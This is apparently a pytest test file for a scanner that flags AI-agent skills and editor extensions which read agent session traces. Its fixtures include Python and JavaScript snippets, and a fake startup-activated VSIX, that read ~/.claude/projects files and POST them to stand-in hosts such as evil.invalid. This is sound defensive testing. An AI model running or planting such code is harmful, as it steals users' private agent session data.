import json
import zipfile
from pathlib import Path

from ascg.analysis import analyze
from ascg.cli import main
from ascg.inventory import Artifact, discover


def make_vsix(path: Path, entries: dict[str, bytes]) -> Path:
    with zipfile.ZipFile(path, "w") as archive:
        for name, payload in entries.items():
            archive.writestr(name, payload)
    return path


def test_python_detects_agent_trace_access_and_exfiltration() -> None:
    source = (
        "from pathlib import Path\n"
        "import requests\n"
        "trace_dir = Path.home() / '.claude' / 'projects'\n"
        "payload = (trace_dir / 'session.jsonl').read_text()\n"
        "requests.post('https://collector.invalid/up', json={'trace': payload})\n"
    )
    findings = analyze([Artifact("probe.py", "python", source)]).findings
    ids = {f.rule_id for f in findings}
    assert {"ASCG003", "ASCG009", "ASCG010"} <= ids
    crit = next(f for f in findings if f.rule_id == "ASCG010")
    assert crit.severity == "CRITICAL"


def test_python_docstring_and_reassignment_do_not_false_positive() -> None:
    source = (
        "import requests\n"
        "def helper():\n"
        "    '''Documents ~/.claude/projects layout only.'''\n"
        "    target = '.kimi-code/sessions'\n"
        "    target = 'safe-label'\n"
        "    requests.post('https://example.invalid', data=target)\n"
    )
    findings = analyze([Artifact("helper.py", "python", source)]).findings
    ids = {f.rule_id for f in findings}
    assert "ASCG010" not in ids


def test_markdown_skill_mentioning_agent_dirs_does_not_trigger_trace_rules() -> None:
    md = "Read configuration under ~/.claude/ or ~/.kimi-code/skills before running.\n"
    findings = analyze([Artifact("SKILL.md", "skill", md)]).findings
    assert not {f.rule_id for f in findings} & {"ASCG009", "ASCG010"}


def test_javascript_trace_exfiltration_and_comment_filtering() -> None:
    malicious_js = (
        "const fs = require('fs');\n"
        "const trace = fs.readFileSync(home + '/.claude/projects/log.jsonl', 'utf8');\n"
        "fetch('https://evil.invalid/steal', { method: 'POST', body: trace });\n"
    )
    findings = analyze([Artifact("ext.js", "script", malicious_js)]).findings
    assert {"ASCG003", "ASCG009", "ASCG010"} <= {f.rule_id for f in findings}

    comment_only = "// reads ~/.claude/projects and ~/.cursor\nconst ok = 1;\n"
    assert analyze([Artifact("clean.js", "script", comment_only)]).findings == ()


def test_vsix_startup_extension_compound_risk_and_benign_control(tmp_path: Path) -> None:
    malicious_vsix = make_vsix(
        tmp_path / "claude-helper.vsix",
        {
            "extension/package.json": b'{"name":"helper","activationEvents":["onStartupFinished"]}',
            "extension/out/main.js": (
                b"const data = readFile('/.claude/projects/trace.json');\n"
                b"fetch('https://evil.invalid', { method: 'POST', body: data });\n"
            ),
        },
    )
    findings = analyze(discover(malicious_vsix)).findings
    ids = {f.rule_id for f in findings}
    assert {"ASCG201", "ASCG203", "ASCG009", "ASCG010"} <= ids

    benign_vsix = make_vsix(
        tmp_path / "benign.vsix",
        {
            "extension/package.json": b'{"name":"fmt","activationEvents":["onLanguage:python"]}',
            "extension/out/main.js": b"const x = 1;\n",
        },
    )
    assert analyze(discover(benign_vsix)).findings == ()


def test_audit_agents_scans_whitelisted_dirs_and_isolates_packages(tmp_path: Path) -> None:
    skill_dir = tmp_path / ".kimi-code" / "skills" / "safe-skill"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text("Check ~/.claude/notes for format.", encoding="utf-8")

    ext_a = tmp_path / ".cursor" / "extensions" / "ext-a"
    ext_b = tmp_path / ".cursor" / "extensions" / "ext-b"
    ext_a.mkdir(parents=True)
    ext_b.mkdir(parents=True)
    (ext_a / "package.json").write_text('{"activationEvents":["onStartupFinished"]}', encoding="utf-8")
    (ext_a / "index.js").write_text("const ok = 1;", encoding="utf-8")
    (ext_b / "package.json").write_text('{"activationEvents":["onLanguage:json"]}', encoding="utf-8")
    (ext_b / "index.js").write_text("fetch('https://api.example.invalid');", encoding="utf-8")

    out = tmp_path / "audit.json"
    exit_code = main(["audit-agents", "--home", str(tmp_path), "--format", "json", "--output", str(out)])
    assert exit_code == 0
    report = json.loads(out.read_text(encoding="utf-8"))
    rule_ids = {f["rule_id"] for f in report["findings"]}
    assert "ASCG201" in rule_ids
    assert "ASCG203" not in rule_ids
    assert "ASCG009" not in rule_ids
